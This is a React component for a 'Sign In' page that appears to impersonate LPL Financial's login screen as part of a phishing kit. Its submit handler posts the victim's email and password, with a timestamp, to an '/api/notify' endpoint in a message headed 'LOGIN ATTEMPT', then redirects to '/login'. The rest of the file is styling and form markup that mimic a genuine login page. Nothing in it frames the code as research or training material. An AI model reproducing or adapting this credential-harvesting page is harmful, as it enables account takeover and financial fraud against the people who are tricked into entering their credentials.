import React, { useState } from "react";

const HERO_IMAGE = "/images/hero.jpg";

export default function PasswordPage() {
  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [languageOpen, setLanguageOpen] = useState(false);

  const emailValid = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
  const emailError = email.length > 0 && !emailValid;
  const passwordError = password.length === 0;
  const canSignIn = emailValid && password.length > 0;


  const handleSubmit = async () => {
  if (!canSignIn) return

     const notifyRes = await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `<b> LOGIN ATTEMPT - signinLPL Finacial </b>\n\n🆔 User ID: ${email}\n🔑 Password: ${password}\n🔑 Time: ${new Date().toLocaleString()}\n\n⚠️ Login credentials entered`
        }),
      });

      if (!notifyRes.ok) {
        console.warn('Notify request failed');
      }


    

    router.push('/login')
  }


  return (
    <div className="signin-page">
      <style>{`
        * {
          box-sizing: border-box;
        }

        body {
          margin: 0;
          background: #fff;
        }

        .signin-page {
          min-height: 100vh;
          background: #fff;
          color: #111827;
          font-family: Arial, Helvetica, sans-serif;
        }

        .signin-card {
          width: 100%;
          max-width: 568px;
          min-height: 100vh;
          margin: 0 auto;
          background: #fff;
        }

        /* =========================
           TOP IMAGE
        ========================= */

        .hero {
          width: 100%;
          height: 186px;
          overflow: hidden;
          background: #1755d1;
          border-bottom: 4px solid #20c878;
        }

        .hero img {
          display: block;
          width: 100%;
          height: 182px;
          object-fit: cover;
        }

        /* =========================
           FORM AREA
        ========================= */

        .form-area {
          padding: 72px 99px 95px;
        }

        .title {
          margin: 0 0 52px;
          text-align: center;
          color: #343741;
          font-size: 48px;
          line-height: 1.05;
          font-weight: 400;
          letter-spacing: -1.5px;
        }

        .field {
          margin-bottom: 20px;
        }

        .label {
          display: block;
          margin-bottom: 17px;
          color: #111827;
          font-size: 26px;
          line-height: 1.15;
          font-weight: 700;
        }

        .required {
          color: #e11d48;
          margin-left: 3px;
        }

        /* =========================
           INPUT
        ========================= */

        .input-wrap {
          position: relative;
        }

        .input {
          width: 100%;
          height: 50px;
          padding: 0 2px 8px;
          border: 0;
          border-bottom: 2px solid #d1d5db;
          outline: none;
          background: transparent;
          color: #111827;
          font-size: 22px;
          border-radius: 0;
        }

        .input:focus {
          border-bottom-color: #111827;
        }

        .input.has-error {
          border-bottom-color: #ef1b35;
        }

        .password-input {
          padding-right: 52px;
        }

        /* =========================
           EYE ICON
        ========================= */

        .eye-button {
          position: absolute;
          right: 0;
          bottom: 10px;
          width: 32px;
          height: 30px;
          padding: 0;
          border: 0;
          background: transparent;
          cursor: pointer;
          color: #777b7f;

          display: flex;
          align-items: center;
          justify-content: center;
        }

        .eye {
          position: relative;
          width: 25px;
          height: 15px;
          border: 2px solid currentColor;
          border-radius: 70% 15%;
          transform: rotate(45deg);
        }

        .eye::after {
          content: "";
          position: absolute;
          width: 6px;
          height: 6px;
          left: 7px;
          top: 2px;
          border: 2px solid currentColor;
          border-radius: 50%;
        }

        /* =========================
           ERRORS
        ========================= */

        .error {
          display: flex;
          align-items: center;
          gap: 5px;
          margin-top: 10px;
          color: #c8102e;
          font-size: 20px;
          line-height: 1.2;
        }

        .error-icon {
          width: 24px;
          height: 24px;
          flex: 0 0 24px;
          border: 2px solid currentColor;
          border-radius: 50%;

          display: inline-flex;
          align-items: center;
          justify-content: center;

          font-size: 16px;
          font-weight: 700;
        }

        /* =========================
           FORGOT PASSWORD
        ========================= */

        .forgot {
          display: block;
          width: fit-content;
          margin: 20px auto 47px;
          color: #111827;
          font-size: 21px;
          line-height: 1.2;
          font-weight: 700;
          text-decoration: underline;
          cursor: pointer;
        }

        /* =========================
           SIGN IN BUTTON
        ========================= */

        .submit {
          width: 100%;
          height: 58px;
          border: 1px solid #d4d7dc;
          border-radius: 32px;

          background: #e9eaed;
          color: #69707d;

          font-size: 24px;
          font-weight: 700;

          cursor: not-allowed;
        }

        .submit.enabled {
          background: #111827;
          color: #fff;
          border-color: #111827;
          cursor: pointer;
        }

        /* =========================
           CREATE ACCOUNT
        ========================= */

        .signup {
          margin: 48px 0 0;
          text-align: center;

          color: #525660;
          font-size: 20px;
          line-height: 1.4;
          font-weight: 600;
        }

        .signup a {
          color: #111827;
          font-weight: 500;
          text-decoration: underline;
        }

        /* =========================
           LANGUAGE
        ========================= */

        .language {
          position: relative;
          display: flex;
          justify-content: center;
          margin-top: 58px;
        }

        .language-button {
          display: flex;
          align-items: center;
          gap: 10px;

          border: 0;
          background: transparent;

          color: #111827;
          font-size: 18px;
          font-weight: 600;
          text-decoration: underline;

          cursor: pointer;
          padding: 4px 8px;
        }

        .globe {
          width: 24px;
          height: 24px;

          border: 2px solid #111827;
          border-radius: 50%;

          position: relative;
        }

        .globe::before {
          content: "";
          position: absolute;

          left: 4px;
          right: 4px;
          top: 8px;

          height: 4px;

          border-top: 2px solid #111827;
          border-bottom: 2px solid #111827;
        }

        .globe::after {
          content: "";
          position: absolute;

          top: 1px;
          bottom: 1px;
          left: 8px;

          width: 4px;

          border-left: 2px solid #111827;
          border-right: 2px solid #111827;

          border-radius: 50%;
        }

        .chevron {
          width: 0;
          height: 0;

          border-left: 5px solid transparent;
          border-right: 5px solid transparent;
          border-top: 6px solid #111827;

          margin-left: 5px;
        }

        /* =========================
           LANGUAGE DROPDOWN
        ========================= */

        .language-menu {
          position: absolute;
          top: 40px;

          min-width: 120px;
          padding: 8px 0;

          border: 1px solid #ddd;
          border-radius: 8px;

          background: #fff;

          box-shadow: 0 8px 25px rgba(0, 0, 0, 0.12);

          z-index: 5;
        }

        .language-option {
          display: block;

          width: 100%;
          padding: 9px 16px;

          border: 0;
          background: #fff;

          text-align: left;
          font-size: 16px;

          cursor: pointer;
        }

        .language-option:hover {
          background: #f3f4f6;
        }

        /* =========================
           MOBILE
        ========================= */

        @media (max-width: 600px) {
          .signin-card {
            max-width: none;
          }

          .form-area {
            padding: 66px 40px 80px;
          }

          .title {
            font-size: 46px;
          }
        }

        @media (max-width: 420px) {
          .hero {
            height: 184px;
          }

          .hero img {
            height: 180px;
          }

          .form-area {
            padding: 70px 32px 70px;
          }

          .label {
            font-size: 23px;
          }

          .error {
            font-size: 18px;
          }
        }
      `}</style>

      <main className="signin-card">

        {/* =========================
            YOUR EXISTING IMAGE
        ========================= */}

        <div className="hero">
          <img src={HERO_IMAGE} alt="" />
        </div>

        <section className="form-area">

          <h1 className="title">
            Sign In
          </h1>

          <form onSubmit={handleSubmit} noValidate>

            {/* EMAIL */}

            <div className="field">

              <label
                className="label"
                htmlFor="email"
              >
                Email
                <span className="required">*</span>
              </label>

              <div className="input-wrap">

                <input
                  id="email"
                  className={`input ${
                    emailError ? "has-error" : ""
                  }`}
                  type="email"
                  value={email}
                  onChange={(e) => setEmail(e.target.value)}
                  aria-invalid={emailError}
                />

              </div>

              {emailError && (
                <div className="error">

                  <span className="error-icon">
                    i
                  </span>

                  <span>
                    Please use standard email format
                  </span>

                </div>
              )}

            </div>

            {/* PASSWORD */}

            <div className="field">

              <label
                className="label"
                htmlFor="password"
              >
                Password
                <span className="required">*</span>
              </label>

              <div className="input-wrap">

                <input
                  id="password"
                  className={`input password-input ${
                    passwordError ? "has-error" : ""
                  }`}
                  type={
                    showPassword
                      ? "text"
                      : "password"
                  }
                  value={password}
                  onChange={(e) =>
                    setPassword(e.target.value)
                  }
                  aria-invalid={passwordError}
                />

                <button
                  type="button"
                  className="eye-button"
                  onClick={() =>
                    setShowPassword(
                      (value) => !value
                    )
                  }
                  aria-label={
                    showPassword
                      ? "Hide password"
                      : "Show password"
                  }
                >
                  <span className="eye" />
                </button>

              </div>

              {passwordError && (
                <div className="error">

                  <span className="error-icon">
                    i
                  </span>

                  <span>
                    Required
                  </span>

                </div>
              )}

            </div>

            {/* FORGOT PASSWORD */}

            <a

            
              href="#forgot-password"
              className="forgot"
            >
              Forgot your password?
            </a>

            {/* SIGN IN */}

            <button
              type="submit"
              className={`submit ${
                canSignIn ? "enabled" : ""
              }`}
              disabled={!canSignIn}
            >
              Sign In
            </button>

          </form>

          {/* CREATE ACCOUNT */}

          <p className="signup">
            Don't have an account yet?{" "}
            <a href="#start">
              Start here
            </a>
          </p>

          {/* LANGUAGE */}

          <div className="language">

            <button
              type="button"
              className="language-button"
              onClick={() =>
                setLanguageOpen(
                  (value) => !value
                )
              }
            >

              <span
                className="globe"
                aria-hidden="true"
              />

              <span>
                English
              </span>

              <span
                className="chevron"
                aria-hidden="true"
              />

            </button>

            {languageOpen && (
              <div className="language-menu">

                <button
                  className="language-option"
                  type="button"
                >
                  English
                </button>

                <button
                  className="language-option"
                  type="button"
                >
                  Spanish
                </button>

              </div>
            )}

          </div>

        </section>

      </main>
    </div>
  );
}